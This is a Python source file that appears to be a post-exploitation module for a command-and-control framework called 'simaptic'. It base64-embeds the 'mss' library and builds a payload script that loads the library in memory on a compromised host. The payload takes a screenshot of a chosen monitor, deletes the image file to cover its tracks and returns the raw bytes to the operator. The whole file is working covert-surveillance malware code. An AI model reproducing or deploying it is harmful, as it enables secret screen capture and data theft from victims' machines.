import base64

from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        path = context.main_menu.install_path / "data/misc/python_modules/mss.zip"
        module_data = path.read_bytes()
        module_data = base64.b64encode(module_data).decode()
        return ModuleResult(
            data="""
import os
import base64
data = "{}"
def run(data):
    rawmodule = base64.b64decode(data)
    zf = zipfile.ZipFile(io.BytesIO(rawmodule), "r")
    if "mss" not in moduleRepo.keys():
        moduleRepo["mss"] = zf
        install_hook("mss")

    from mss import mss
    m = mss()
    file = m.shot(mon={},output='{}')
    raw = open(file, 'rb').read()
    run_command('rm -f %s' % (file))
    print(raw)

run(data)
""".format(
                module_data,
                context.params["Monitor"],
                context.params["SavePath"],
            )
        )
